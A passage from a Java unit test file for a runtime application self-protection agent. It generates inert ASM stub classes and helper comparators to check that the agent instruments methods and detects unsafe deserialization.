        init.visitMethodInsn(Opcodes.INVOKESPECIAL, "java/lang/Object", "<init>", "()V", false);
        init.visitInsn(Opcodes.RETURN);
        init.visitMaxs(1, 1);
        init.visitEnd();

        MethodVisitor newTransformer =
                cw.visitMethod(
                        Opcodes.ACC_PUBLIC,
                        "newTransformer",
                        "()Ljavax/xml/transform/Transformer;",
                        null,
                        null);
        newTransformer.visitCode();
        newTransformer.visitInsn(Opcodes.ACONST_NULL);
        newTransformer.visitInsn(Opcodes.ARETURN);
        newTransformer.visitMaxs(1, 1);
        newTransformer.visitEnd();

        MethodVisitor getOutputProperties =
                cw.visitMethod(
                        Opcodes.ACC_PUBLIC,
                        "getOutputProperties",
                        "()Ljava/util/Properties;",
                        null,
                        null);
        getOutputProperties.visitCode();
        getOutputProperties.visitInsn(Opcodes.ACONST_NULL);
        getOutputProperties.visitInsn(Opcodes.ARETURN);
        getOutputProperties.visitMaxs(1, 1);
        getOutputProperties.visitEnd();

        cw.visitEnd();
        return cw.toByteArray();
    }

    private static final class SerializableInvocationHandler
            implements InvocationHandler, Serializable {
        private static final long serialVersionUID = 1L;

        @Override
        public Object invoke(Object proxy, Method method, Object[] args) {
            return null;
        }
    }

    private static byte[] generatePrimitiveArgServiceClass() {
        ClassWriter cw = new ClassWriter(ClassWriter.COMPUTE_MAXS);
        cw.visit(
                Opcodes.V17,
                Opcodes.ACC_PUBLIC | Opcodes.ACC_SUPER,
                "com/corp/custom/PrimitiveService",
                null,
                "java/lang/Object",
                null);

        MethodVisitor init = cw.visitMethod(Opcodes.ACC_PUBLIC, "<init>", "()V", null, null);
        init.visitCode();
        init.visitVarInsn(Opcodes.ALOAD, 0);
        init.visitMethodInsn(Opcodes.INVOKESPECIAL, "java/lang/Object", "<init>", "()V", false);
        init.visitInsn(Opcodes.RETURN);
        init.visitMaxs(1, 1);
        init.visitEnd();

        // compute(boolean b, int i, long l, double d, String s) -> returns s (slot 7: 0=this, 1=b, 2=i, 3-4=l, 5-6=d, 7=s)
        MethodVisitor compute =
                cw.visitMethod(
                        Opcodes.ACC_PUBLIC,
                        "compute",
                        "(ZIJDLjava/lang/String;)Ljava/lang/String;",
                        null,
                        null);
        compute.visitCode();
        compute.visitVarInsn(Opcodes.ALOAD, 7);
        compute.visitInsn(Opcodes.ARETURN);
        compute.visitMaxs(1, 8);
        compute.visitEnd();

        cw.visitEnd();
        return cw.toByteArray();
    }

    private static int countOccurrences(String haystack, String needle) {
        int count = 0;
        int idx = 0;
        while ((idx = haystack.indexOf(needle, idx)) >= 0) {
            count++;
            idx += needle.length();
        }
        return count;
    }

    private static boolean methodContainsSpyOnMethodEntry(byte[] bytecode, String targetMethod) {
        AtomicBoolean found = new AtomicBoolean(false);
        new ClassReader(bytecode)
                .accept(
                        new ClassVisitor(Opcodes.ASM9) {
                            @Override
                            public MethodVisitor visitMethod(
                                    int access,
                                    String name,
                                    String descriptor,
                                    String signature,
                                    String[] exceptions) {
                                if (!targetMethod.equals(name)) {
                                    return null;
                                }
                                return new MethodVisitor(Opcodes.ASM9) {
                                    @Override
                                    public void visitMethodInsn(
                                            int opcode,
                                            String owner,
                                            String insnName,
                                            String insnDesc,
                                            boolean isInterface) {
                                        if (opcode == Opcodes.INVOKESTATIC
                                                && "io/xdr/rasp/spy/SpyDispatcher".equals(owner)
                                                && "onMethodEntry".equals(insnName)) {
                                            found.set(true);
                                        }
                                    }
                                };
                            }
                        },
                        0);
        return found.get();
    }

    private static final class InMemoryTestClassLoader extends ClassLoader {
        private final Set<String> backedInternalNames;

        InMemoryTestClassLoader(ClassLoader parent, Set<String> backedInternalNames) {
            super(parent);
            this.backedInternalNames = backedInternalNames;
        }

        Class<?> define(String binaryName, byte[] bytecode) {
            return defineClass(binaryName, bytecode, 0, bytecode.length);
        }

        @Override
        public URL getResource(String name) {
            if (name != null && name.endsWith(".class")) {
                String internal = name.substring(0, name.length() - 6);
                if (backedInternalNames.contains(internal)) {
                    return RaspAuditRemediationTest.class.getResource(
                            "/io/xdr/rasp/RaspAuditRemediationTest.class");
                }
            }
            return super.getResource(name);
        }
    }

    private static final class DeepStackTestComparator implements Comparator<String>, Serializable {
        private static final long serialVersionUID = 1L;

        @Override
        public int compare(String a, String b) {
            DeserializationDetector det = DEEP_PQ_DETECTOR.get();
            if (det != null) {
                bounceDeserCheck(det, 70);
            }
            return a.compareTo(b);
        }
    }

    private static final class NonJdkProbeComparator implements Comparator<String>, Serializable {
        private static final long serialVersionUID = 1L;

        @Override
        public int compare(String a, String b) {
            return a.compareTo(b);
        }
    }
}
